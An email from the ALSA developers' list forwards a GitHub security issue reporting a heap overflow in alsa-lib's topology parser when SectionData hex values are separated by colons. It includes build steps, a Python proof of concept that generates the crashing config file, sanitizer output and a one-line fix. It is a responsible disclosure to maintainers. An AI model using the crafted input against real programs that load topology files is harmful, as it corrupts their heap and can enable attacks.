Received: from alsa0.perex.cz (alsa0.perex.cz [77.48.224.243])
	(using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384 (256/256 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 74B62606A31F
	for <alsa-devel@archiver.kernel.org>; Sat,  2 Jan 2027 07:17:15 +0000 (UTC)
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (1024-bit key, unprotected) header.d=alsa-project.org header.i=@alsa-project.org header.a=rsa-sha256 header.s=default header.b=oWoaAOca
Received: from alsa1.perex.cz (alsa1.perex.cz [45.14.194.44])
	(using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384 (256/256 bits)
	 key-exchange X25519 server-signature RSA-PSS (4096 bits) server-digest SHA256)
	(No client certificate requested)
	by alsa0.perex.cz (Postfix) with ESMTPS id 1C7606020A;
	Sat,  2 Jan 2027 08:17:08 +0100 (CET)
DKIM-Filter: OpenDKIM Filter v2.11.0 alsa0.perex.cz 1C7606020A
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/simple; d=alsa-project.org;
	s=default; t=1798874233;
	bh=TjwV7C05CSXv4dIOrZgyzWWdBPS53ujbLao5dQ3Fczk=;
	h=From:To:In-Reply-To:References:Subject:Date:List-Id:List-Archive:
	 List-Help:List-Owner:List-Post:List-Subscribe:List-Unsubscribe:
	 From;
	b=oWoaAOca3qoxyrde4NA3mnFINZZUDQmxoKULwzGx1OLcSyXZmb3A396yP6OpnBKLs
	 Hp70AdyxzFP480YplyJtYAHDrU1O0KpCam4MlmSRINpoC1penPaLem2RCq7Ye+1oiQ
	 ca65Z0vWCwkIF+rcASYca3NUpYfL2j1vtvWMhdY0=
Received: by alsa1.perex.cz (Postfix, from userid 50401)
	id D435FF80602; Sat,  2 Jan 2027 08:16:44 +0100 (CET)
Received: from mailman-core.alsa-project.org (mailman-core.alsa-project.org [10.254.200.10])
	by alsa1.perex.cz (Postfix) with ESMTP id 6E942F80608;
	Sat,  2 Jan 2027 08:16:44 +0100 (CET)
Received: by alsa1.perex.cz (Postfix, from userid 50401)
	id 66702F8026D; Sat,  2 Jan 2027 08:16:38 +0100 (CET)
X-Spam-Checker-Version: SpamAssassin 4.0.1 (2024-03-26) on
	aws-us-west-2-korg-listserv-alma10-1
X-Spam-Level: 
X-Spam-Status: No, score=-11.1 required=3.0 tests=BAYES_00,DKIM_SIGNED,
	DKIM_VALID,DKIM_VALID_AU,DKIM_VALID_EF,MAILING_LIST_MULTI,
	MENTIONS_GIT_HOSTING,SPF_HELO_PASS,SPF_PASS autolearn=ham
	autolearn_force=no version=4.0.1
Authentication-Results: alsa1.perex.cz; arc=none smtp.remote-ip=45.14.194.44
ARC-Seal: i=1; d=alsa-project.org; s=arc; a=rsa-sha256; cv=none; t=1798874197;
	b=CEgF3DbS3QbUlyzxO30ZawL+3OZClzwt2mebCd6jUS2ybrDJe0YFOYlLVqAX7aNvi2/g
	 4ALea945W+YiCR0Sp2X30alGhfFATT8xpQbczqASy7EfnWNjWbtwD1oqbteuA1/ONuoDH
	 9pH3RRARJU4YXaqruQcdUK74uzeGMcg52gFMZT3UNGAAZi+/kOhG5dQzeIGBVb7AUx0dF
	 lmuPxcrH5qxUQrjADhsE623jsiv7Jei1naLsU3ovDA1dMPRT+9rzwi3h+e1CBesNHV9mz
	 SQ0SMftArWNLXBM7ZmUu2SBQnESm9QxrjY4AS9V5lZOB4tR/RMpq8P0tkVFFMuUv1wA==
ARC-Message-Signature: i=1; d=alsa-project.org; s=arc; a=rsa-sha256;
	c=relaxed/simple; t=1798874197;
	h=MIME-Version:From:To:Message-Id:Subject;
	bh=TjwV7C05CSXv4dIOrZgyzWWdBPS53ujbLao5dQ3Fczk=;
	b=Zpllhy+GS0NHIp0ShUCLjaFMXG3l6FUBoBZzJsSdXv44+MKi2graNGIFSE4m3sRhYH5M
	 SgeKpBFGB4bUj6XMZKMF5bfs0btst3F3kmwBXm4/bVdsyuZqv+TRa+cvUV4dFqymXay7U
	 LGZy9SZUmkndgTNul+jCXaB/yzW2mowWTSWgmE8Y/WhzPs0EnNsob8r9grEwmpY5GULM4
	 019qhes9fspT46K7HNQ4iJd2EM3Kz35DA9O2pEH+QErj255l6UvrhWHeKcZlZ3Ba8KGiC
	 yVEoxtWkRH8+ghuAAidfjYKivsB6Tek2vekpI3fS0V5sGKFwHsohVrVzxefGRGnNJVw==
ARC-Authentication-Results: i=1; alsa1.perex.cz;
	arc=none smtp.remote-ip=45.14.194.44
Received: from webhooks-bot.alsa-project.org (vmi2259423.contaboserver.net
 [45.14.194.44])
	by alsa1.perex.cz (Postfix) with ESMTP id AB342F801F5
	for <alsa-devel@alsa-project.org>; Sat,  2 Jan 2027 08:16:36 +0100 (CET)
DKIM-Filter: OpenDKIM Filter v2.11.0 alsa1.perex.cz AB342F801F5
X-Archived-By: <archiver.kernel.org>
MIME-Version: 1.0
Content-Type: text/plain; charset="us-ascii"
Content-Transfer-Encoding: 7bit
From: GitHub issues - opened <github@alsa-project.org>
To: alsa-devel@alsa-project.org
Message-Id: <18f6e28cf0880b00-webhooks-bot@alsa-project.org>
In-Reply-To: <18f6e28cf07f5f00-webhooks-bot@alsa-project.org>
References: <18f6e28cf07f5f00-webhooks-bot@alsa-project.org>
Subject: [Security] topology: heap overflow write when SectionData values are
 separated by colons
Date: Sat,  2 Jan 2027 08:16:38 +0100 (CET)
Message-ID-Hash: 6EBHAFOEXFUDXXEXCZFZ4QD3V4YK2ZDH
X-Message-ID-Hash: 6EBHAFOEXFUDXXEXCZFZ4QD3V4YK2ZDH
X-MailFrom: github@alsa-project.org
X-Mailman-Rule-Misses: dmarc-mitigation; no-senders; approved; loop;
 banned-address; header-match-alsa-devel.alsa-project.org-0;
 header-match-alsa-devel.alsa-project.org-1; emergency; member-moderation;
 nonmember-moderation; administrivia; implicit-dest; max-recipients; max-size;
 news-moderation; no-subject; digests; suspicious-header
X-Mailman-Version: 3.3.10
Precedence: list
List-Id: "Alsa-devel mailing list for ALSA developers -
 http://www.alsa-project.org" <alsa-devel.alsa-project.org>
Archived-At: 
 <https://mailman.alsa-project.org/hyperkitty/list/alsa-devel@alsa-project.org/message/6EBHAFOEXFUDXXEXCZFZ4QD3V4YK2ZDH/>
List-Archive: 
 <https://mailman.alsa-project.org/hyperkitty/list/alsa-devel@alsa-project.org/>
List-Help: <mailto:alsa-devel-request@alsa-project.org?subject=help>
List-Owner: <mailto:alsa-devel-owner@alsa-project.org>
List-Post: <mailto:alsa-devel@alsa-project.org>
List-Subscribe: <mailto:alsa-devel-join@alsa-project.org>

alsa-project/alsa-lib issue #557 was opened from OwenSanzas:

# topology: heap overflow write when SectionData values are separated by colons

## Summary

A release build of `alsatplg` ends with SIGABRT on the input below. Heap write of attacker-chosen length and content.

Tested with alsa-lib git 8b5f6c1a6c36 and alsa-utils git b61ec9e8a25b, x86_64, clang.

## Root cause

`src/topology/data.c:375 get_hex_num()`

`get_hex_num()` sizes the buffer. For values that start with `0x` it counts only commas, but `copy_data_hex()` splits the string at `",:"`. A list such as `0x1:2:3:4` is counted as one value and written as four.

## Steps to reproduce

```sh
git clone https://github.com/alsa-project/alsa-lib
git clone https://github.com/alsa-project/alsa-utils
cd alsa-lib && autoreconf -fi && ./configure --enable-static --disable-shared CC=clang \
  CFLAGS="-g -O1 -fsanitize=address -fno-omit-frame-pointer" LDFLAGS=-fsanitize=address && make -j8; cd ..
printf '#define SND_UTIL_VERSION_STR "git"\n#define ALSA_TOPOLOGY_PLUGIN_DIR "."\n' > aconfig.h
clang -g -fsanitize=address -I. -Ialsa-utils/include -Ialsa-lib/include alsa-utils/topology/*.c alsa-lib/src/topology/.libs/libatopology.a \
  -Wl,--whole-archive alsa-lib/src/.libs/libasound.a -Wl,--no-whole-archive -lm -ldl -lpthread -lrt -o alsatplg
python3 - > poc.conf <<'EOF'
print('SectionData."d" { bytes "0x1%s" }' % ''.join(':%x' % (i % 16) for i in range(4000)))
EOF
./alsatplg -c poc.conf -o out.tplg
```

```
AddressSanitizer: heap-buffer-overflow
WRITE of size 1
    write_hex  src/topology/data.c:427
    copy_data_hex  src/topology/data.c:455
    tplg_parse_data_hex  src/topology/data.c:517
    tplg_parse_data  src/topology/data.c:1386
    tplg_parse_compound  src/topology/parser.c:90
    tplg_parse_config  src/topology/parser.c:138
    tplg_load_config  src/topology/parser.c:161
    snd_tplg_load  src/topology/parser.c:225
    load_topology  alsa-utils/topology/topology.c:154
```

Without AddressSanitizer: an unmodified release build of `alsatplg` ends with SIGABRT, 3 of 3 runs.

## Impact

- Type: heap-buffer-overflow (CWE-787)
- `alsatplg` and every program that calls `snd_tplg_load()` corrupt the heap when they load a crafted topology file.

## Suggested fix

Count `:` as a separator in `get_hex_num()`, as `copy_data_hex()` does.

Could you please let me know whether a CVE has been or will be requested?

Reported by Ze Sheng (Team FuzzingBrain / Aisle Research).

Issue URL     : https://github.com/alsa-project/alsa-lib/issues/557
Repository URL: https://github.com/alsa-project/alsa-lib
